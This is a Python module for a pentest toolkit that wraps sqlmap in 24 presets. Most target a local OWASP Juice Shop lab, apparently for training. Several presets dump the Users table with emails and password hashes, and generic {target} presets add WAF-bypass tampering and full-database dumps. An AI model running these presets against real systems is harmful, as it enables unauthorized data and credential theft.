import shlex

NAME = "SQL Injection"
HELP = "SQLi testing with sqlmap (15 scenarios)"
DESCRIPTION = "SQL injection detection and exploitation (sqlmap, 15 presets)"
CATEGORIES = ["Input Validation Testing"]
ARGUMENTS_HINT = "-u URL [flags]"
CLI_ALIASES = ["sqli"]

# Ordered by likelihood of success on Juice Shop
PRESETS = [
    # ===== Juice Shop: Login endpoint (MOST LIKELY TO WORK) =====
    {
        "name": "1. Login JSON (Juice Shop classic)",
        "desc": "SQLi in POST /rest/user/login (JSON) - THE classic Juice Shop SQLi",
        "tool": "sqlmap",
        "args": [
            "-u", "http://localhost:3000/rest/user/login",
            "--data", '{"email":"test@test.com*","password":"test"}',
            "--headers", "Content-Type: application/json",
            "--dbms=sqlite", "--batch", "--level=3", "--risk=2",
            "--ignore-code", "401",  # <-- این خط اضافه شود

        ],
    },
    {
        "name": "2. Login JSON (deeper)",
        "desc": "Login SQLi with deeper test (level 3, risk 2)",
        "tool": "sqlmap",
        "args": [
            "-u", "http://localhost:3000/rest/user/login",
            "--data", '{"email":"test@test.com*","password":"test"}',
            "--headers", "Content-Type: application/json",
            "--dbms=sqlite", "--batch", "--level=3", "--risk=2",
            "--ignore-code", "401",  # <-- این خط اضافه شود

        ],
    },
    {
        "name": "3. Login JSON (UNION only)",
        "desc": "Login SQLi - UNION technique only (fast)",
        "tool": "sqlmap",
        "args": [
            "-u", "http://localhost:3000/rest/user/login",
            "--data", '{"email":"test@test.com*","password":"test"}',
            "--headers", "Content-Type: application/json",
            "--dbms=sqlite", "--technique=U",
            "--ignore-code", "401",  # <-- این خط اضافه شود
            "--batch", "--level=1", "--risk=1",
        ],
    },
    {
        "name": "4. Login JSON (tamper)",
        "desc": "Login SQLi with space2comment tamper",
        "tool": "sqlmap",
        "args": [
            "-u", "http://localhost:3000/rest/user/login",
            "--data", '{"email":"test@test.com*","password":"test"}',
            "--headers", "Content-Type: application/json",
            "--dbms=sqlite", "--tamper=space2comment",
            "--ignore-code", "401",  # <-- این خط اضافه شود
            "--batch", "--level=3", "--risk=2",
        ],
    },

    # ===== Juice Shop: Search endpoint =====
    {
        "name": "5. Search level 5 (deep)",
        "desc": "Search endpoint /rest/products/search - very deep test",
        "tool": "sqlmap",
        "args": [
            "-u", "http://localhost:3000/rest/products/search?q=test",
            "--dbms=sqlite", "--batch", "--level=5", "--risk=3",
        ],
    },
    {
        "name": "6. Search + tamper + random UA",
        "desc": "Search endpoint with WAF bypass and random user-agent",
        "tool": "sqlmap",
        "args": [
            "-u", "http://localhost:3000/rest/products/search?q=test",
            "--tamper=space2comment", "--random-agent",
            "--dbms=sqlite", "--batch", "--level=3", "--risk=2",
        ],
    },
    {
        "name": "7. Search with explicit param q",
        "desc": "Search endpoint with --param=q to focus on it",
        "tool": "sqlmap",
        "args": [
            "-u", "http://localhost:3000/rest/products/search?q=test",
            "--param=q", "--dbms=sqlite",
            "--batch", "--level=3", "--risk=2",
        ],
    },

    # ===== Generic (use {target}) =====
    {
        "name": "8. Generic: Basic GET test",
        "desc": "Basic GET parameter test (level 1, risk 1)",
        "tool": "sqlmap",
        "args": [
            "-u", "{target}", "--batch", "--level=1", "--risk=1",
        ],
    },
    {
        "name": "9. Generic: POST form test",
        "desc": "Test form-encoded POST body",
        "tool": "sqlmap",
        "args": [
            "-u", "{target}", "--method=POST", "--data", "{data}",
            "--batch", "--level=1", "--risk=1",
        ],
    },
    {
        "name": "10. Generic: Cookie test",
        "desc": "Test cookie values for SQLi",
        "tool": "sqlmap",
        "args": [
            "-u", "{target}", "--cookie", "{cookie}",
            "--batch", "--level=1", "--risk=1",
        ],
    },
    {
        "name": "11. Generic: UNION-based only",
        "desc": "Fast UNION-based test only",
        "tool": "sqlmap",
        "args": [
            "-u", "{target}", "--technique=U",
            "--batch", "--level=1", "--risk=1",
        ],
    },
    {
        "name": "12. Generic: Time-based blind",
        "desc": "Time-based blind SQLi detection",
        "tool": "sqlmap",
        "args": [
            "-u", "{target}", "--technique=T",
            "--batch", "--level=1", "--risk=1",
        ],
    },
    {
        "name": "13. Generic: SQLite DBMS hint",
        "desc": "Force SQLite DBMS (useful for Juice Shop)",
        "tool": "sqlmap",
        "args": [
            "-u", "{target}", "--dbms=sqlite",
            "--batch", "--level=1", "--risk=1",
        ],
    },
    {
        "name": "14. Generic: WAF bypass (tamper)",
        "desc": "Use space2comment tamper to bypass WAF",
        "tool": "sqlmap",
        "args": [
            "-u", "{target}", "--tamper=space2comment",
            "--batch", "--level=1", "--risk=1",
        ],
    },
    {
        "name": "15. Generic: Dump all tables",
        "desc": "Dump all databases/tables (after finding)",
        "tool": "sqlmap",
        "args": [
            "-u", "{target}", "--dump-all",
            "--batch", "--level=1", "--risk=1",
        ],
    },
# ===== Juice Shop: Data extraction (after SQLi confirmed) =====
    {
        "name": "16. List databases (login SQLi)",
        "desc": "List all databases via the login SQLi",
        "tool": "sqlmap",
        "args": [
            "-u", "http://localhost:3000/rest/user/login",
            "--data", '{"email":"test@test.com*","password":"test"}',
            "--headers", "Content-Type: application/json",
            "--dbms=sqlite", "--level=3", "--risk=2", "--ignore-code", "401",
            "--dbs", "--batch",
        ],
    },
    {
        "name": "17. List tables in main DB",
        "desc": "List tables (SQLite main DB)",
        "tool": "sqlmap",
        "args": [
            "-u", "http://localhost:3000/rest/user/login",
            "--data", '{"email":"test@test.com*","password":"test"}',
            "--headers", "Content-Type: application/json",
            "--dbms=sqlite", "--level=3", "--risk=2", "--ignore-code", "401",
            "--tables", "--batch",
        ],
    },
    {
        "name": "18. Dump Users table",
        "desc": "Dump the Users table (emails + password hashes)",
        "tool": "sqlmap",
        "args": [
            "-u", "http://localhost:3000/rest/user/login",
            "--data", '{"email":"test@test.com*","password":"test"}',
            "--headers", "Content-Type: application/json",
            "--dbms=sqlite", "--level=3", "--risk=2", "--ignore-code", "401",
            "-T", "Users", "--dump", "--batch",
        ],
    },
    {
        "name": "19. List tables (no-cast)",
        "desc": "List tables via login SQLi using --no-cast",
        "tool": "sqlmap",
        "args": [
            "-u", "http://localhost:3000/rest/user/login",
            "--data", '{"email":"test@test.com*","password":"test"}',
            "--headers", "Content-Type: application/json",
            "--dbms=sqlite", "--level=3", "--risk=2", "--ignore-code", "401",
            "--tables", "--no-cast", "--batch",
        ],
    },
    {
        "name": "20. Manual table names via sqlite_master (no-cast)",
        "desc": "Extract table names from sqlite_master using --sql-query --no-cast",
        "tool": "sqlmap",
        "args": [
            "-u", "http://localhost:3000/rest/user/login",
            "--data", '{"email":"test@test.com*","password":"test"}',
            "--headers", "Content-Type: application/json",
            "--dbms=sqlite", "--level=3", "--risk=2", "--ignore-code", "401",
            "--sql-query", "SELECT group_concat(tbl_name) FROM sqlite_master WHERE type='table' AND tbl_name NOT LIKE 'sqlite_%'",
            "--hex", "--batch",
        ],
    },
    {
        "name": "21. UNION attack on search (Juice Shop classic)",
        "desc": "Use UNION technique with prefix to dump the database",
        "tool": "sqlmap",
        "args": [
            "-u", "http://localhost:3000/rest/products/search?q=test",
            "-p", "q",
            "--dbms=sqlite",
            "--technique=U",
            "--prefix", "')) ",
            "--level=5",
            "--risk=3",
            "--dump-all",
            "--no-cast",
            "--no-escape",
            "--flush-session",
            "--batch",
        ],
    },
    {
        "name": "22. Users emails (group_concat)",
        "desc": "Extract only Users emails via sql-query",
        "tool": "sqlmap",
        "args": [
            "-u", "http://localhost:3000/rest/products/search?q=test",
            "-p", "q",
            "--dbms=sqlite", "--technique=U", "--prefix", "')) ",
            "--sql-query", "SELECT group_concat(email) FROM Users",
            "--no-cast", "--no-escape", "--batch",
        ],
    },
    {
        "name": "23. Users emails + passwords",
        "desc": "Extract Users emails and password hashes",
        "tool": "sqlmap",
        "args": [
            "-u", "http://localhost:3000/rest/products/search?q=test",
            "-p", "q",
            "--dbms=sqlite", "--technique=U", "--prefix", "')) ",
            "--sql-query", "SELECT group_concat(email||':'||password) FROM Users",
            "--no-cast", "--no-escape", "--batch",
        ],
    },
    {
        "name": "24. Users table only (targeted dump)",
        "desc": "Dump only Users table (not all tables)",
        "tool": "sqlmap",
        "args": [
            "-u", "http://localhost:3000/rest/products/search?q=test",
            "-p", "q",
            "--dbms=sqlite", "--technique=U", "--prefix", "')) ",
            "-T", "Users",
            "--dump",
            "--no-cast", "--no-escape", "--batch",
        ],
    },
]


def parse_cli(rest):
    try:
        args = shlex.split(rest)
    except ValueError:
        args = rest.split()
    if not args:
        return None
    return {"args": args}


def execute(args):
    from tools import external
    return external.execute({"tool": "sqlmap", "args": args.get("args", [])})


def preview(args):
    return f"[sqlmap] {' '.join(args.get('args', []))}"


def interactive_run():
    from ._runner import run_presets
    run_presets(PRESETS, NAME)